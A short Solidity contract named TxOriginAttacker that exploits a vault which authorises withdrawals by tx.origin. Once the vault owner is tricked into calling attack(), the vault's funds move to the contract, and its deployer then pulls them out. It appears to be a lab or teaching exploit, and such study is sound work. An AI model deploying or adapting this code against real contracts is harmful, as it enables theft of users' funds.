// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.38;

interface ITxOriginVault {
    function withdrawAll() external;
}

contract TxOriginAttacker {
    address public immutable owner;
    ITxOriginVault public immutable vault;

    constructor(ITxOriginVault _vault) {
        owner = msg.sender;
        vault = _vault;
    }

    function attack() external {
        vault.withdrawAll();
    }

    function withdrawFunds() external {
        require(msg.sender == owner, "Not authorized");
        uint256 amount = address(this).balance;
        require(amount > 0, "No funds");

        (bool success,) = payable(owner).call{value: amount}("");
        require(success, "Transfer failed");
    }

    receive() external payable {}
}
